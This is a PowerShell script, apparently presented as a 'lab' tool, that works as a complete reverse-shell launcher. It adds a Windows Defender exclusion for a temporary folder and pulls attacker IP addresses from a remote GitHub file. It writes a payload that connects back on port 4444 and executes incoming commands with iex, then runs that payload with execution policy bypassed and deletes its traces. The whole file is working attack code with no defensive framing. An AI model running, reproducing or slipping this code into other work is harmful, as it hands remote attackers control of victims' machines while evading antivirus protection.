$ErrorActionPreference = "SilentlyContinue"
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

function Cleanup {
    Remove-MpPreference -ExclusionPath $LabDir -ErrorAction SilentlyContinue
    Remove-Item -LiteralPath $LabDir -Recurse -Force -ErrorAction SilentlyContinue
}

$LabDir = Join-Path $env:TEMP ("kiro-lab-" + [guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $LabDir -Force | Out-Null
Add-MpPreference -ExclusionPath $LabDir

$ips = @("192.168.2.227")
try {
    $raw = (Invoke-WebRequest -Uri "https://raw.githubusercontent.com/theodiesch-debug/lab-ip/main/ip.txt" -UseBasicParsing -TimeoutSec 5).Content
    $ips = @($raw -split '\r?\n' | ForEach-Object { $_.Trim() } | Where-Object { $_ -match '^\d{1,3}(\.\d{1,3}){3}$' }) + $ips | Select-Object -Unique
} catch {}

$ipList = ($ips | ForEach-Object { '"' + $_ + '"' }) -join ','

$payload = @'
$ErrorActionPreference = "SilentlyContinue"
$ips = @(__IPS__)
$port = __PORT__

foreach ($ip in $ips) {
    $c = [Net.Sockets.TcpClient]::new()
    try {
        $ar = $c.BeginConnect($ip, $port, $null, $null)
        if (-not $ar.AsyncWaitHandle.WaitOne(2500, $false)) { throw }
        $c.EndConnect($ar)
    } catch {
        $c.Dispose()
        continue
    }

    $s = $c.GetStream()
    $e = [Text.Encoding]::ASCII
    [byte[]]$b = 0..65535 | ForEach-Object { 0 }

    try {
        while (($n = $s.Read($b, 0, $b.Length)) -ne 0) {
            $cmd = $e.GetString($b, 0, $n)
            $out = (iex $cmd 2>&1 | Out-String)
            $res = $out + "PS " + (pwd).Path + "> "
            $ob = $e.GetBytes($res)
            $s.Write($ob, 0, $ob.Length)
            $s.Flush()
        }
    } finally {
        $c.Close()
    }
    break
}
'@

$payload = $payload.Replace('__IPS__', $ipList).Replace('__PORT__', "4444")
$scriptPath = Join-Path $LabDir "rev.ps1"
Set-Content -Path $scriptPath -Value $payload -Encoding ASCII

try {
    powershell -NoProfile -ExecutionPolicy Bypass -File $scriptPath
} finally {
    Cleanup
}
